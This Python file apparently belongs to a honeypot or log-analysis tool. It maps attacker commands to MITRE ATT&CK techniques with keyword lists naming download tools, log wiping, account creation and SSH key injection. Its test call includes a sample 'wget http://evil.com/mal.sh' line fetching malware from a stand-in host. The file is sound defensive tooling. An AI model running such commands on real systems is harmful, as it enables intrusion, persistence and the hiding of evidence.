def map_to_mitre(label_counts: dict, commands: list) -> list:
    techniques = []

    cmd_text = " ".join(commands).lower()

    # T1595 - Active Scanning
    if label_counts.get("recon", 0) >= 2:
        techniques.append({
            "id": "T1595",
            "name": "Active Scanning",
            "tactic": "Reconnaissance"
        })

    # T1592 - Gather Victim Host Information
    if any(kw in cmd_text for kw in ["uname", "ifconfig", "cat /proc", "free -m", "lscpu"]):
        techniques.append({
            "id": "T1592",
            "name": "Gather Victim Host Information",
            "tactic": "Reconnaissance"
        })

    # T1110 - Brute Force
    if label_counts.get("brute_force", 0) > 0:
        techniques.append({
            "id": "T1110",
            "name": "Brute Force",
            "tactic": "Credential Access"
        })

    # T1078 - Valid Accounts (successful login after brute force)
    if label_counts.get("brute_force", 0) > 0 and label_counts.get("recon", 0) > 0:
        techniques.append({
            "id": "T1078",
            "name": "Valid Accounts",
            "tactic": "Defense Evasion"
        })

    # T1059 - Command and Scripting Interpreter
    if any(kw in cmd_text for kw in ["sh ", "bash", "python", "perl", "ruby"]):
        techniques.append({
            "id": "T1059",
            "name": "Command and Scripting Interpreter",
            "tactic": "Execution"
        })

    # T1021 - Remote Services (lateral movement)
    if label_counts.get("lateral_movement", 0) > 0:
        techniques.append({
            "id": "T1021",
            "name": "Remote Services",
            "tactic": "Lateral Movement"
        })

    # T1083 - File and Directory Discovery
    if any(kw in cmd_text for kw in ["ls ", "find /", "pwd", "cat /etc"]):
        techniques.append({
            "id": "T1083",
            "name": "File and Directory Discovery",
            "tactic": "Discovery"
        })

    # T1105 - Ingress Tool Transfer (downloading malware)
    if any(kw in cmd_text for kw in ["wget ", "curl ", "tftp ", "ftpget"]):
        techniques.append({
            "id": "T1105",
            "name": "Ingress Tool Transfer",
            "tactic": "Command and Control"
        })

    # T1070 - Indicator Removal (cleanup)
    if any(kw in cmd_text for kw in ["rm -rf", "history -c", "unset hist"]):
        techniques.append({
            "id": "T1070",
            "name": "Indicator Removal",
            "tactic": "Defense Evasion"
        })

    # T1053 - Scheduled Task (crontab)
    if "crontab" in cmd_text:
        techniques.append({
            "id": "T1053",
            "name": "Scheduled Task/Job",
            "tactic": "Persistence"
        })

    # T1136 - Create Account
    if any(kw in cmd_text for kw in ["useradd", "adduser"]):
        techniques.append({
            "id": "T1136",
            "name": "Create Account",
            "tactic": "Persistence"
        })

    # T1098 - Account Manipulation (SSH key injection)
    if "authorized_keys" in cmd_text:
        techniques.append({
            "id": "T1098",
            "name": "Account Manipulation",
            "tactic": "Persistence"
        })

    # T1041 - Exfiltration Over C2 Channel
    if label_counts.get("exfiltration", 0) > 0:
        techniques.append({
            "id": "T1041",
            "name": "Exfiltration Over C2 Channel",
            "tactic": "Exfiltration"
        })

    # Remove duplicates
    seen = set()
    unique = []
    for t in techniques:
        if t["id"] not in seen:
            seen.add(t["id"])
            unique.append(t)

    return unique


if __name__ == "__main__":
    test = map_to_mitre(
        label_counts={"recon": 3, "exfiltration": 2, "persistence": 1},
        commands=["uname -a", "wget http://evil.com/mal.sh", "crontab -e", "authorized_keys"]
    )
    for t in test:
        print(f"  {t['id']} — {t['name']} ({t['tactic']})")
